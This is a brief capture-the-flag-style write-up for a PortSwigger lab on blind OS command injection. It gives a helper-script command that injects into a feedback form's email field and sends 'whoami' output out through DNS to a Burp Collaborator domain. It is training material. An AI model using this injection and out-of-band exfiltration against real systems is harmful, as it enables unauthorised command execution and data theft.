# Blind OS command injection with out-of-band data exfiltration

https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band-data-exfiltration

## Exploit

1. `python -m lib.cmdi.oob <lab-url> <collaborator-domain> --path /feedback/submit --param email --base x --data whoami --body 'csrf=<csrf>&name=x&email=x&subject=x&message=x'` (needs Burp Collaborator)
2. Read the exfiltrated output from the DNS interaction (`<output>.<collaborator-domain>`).
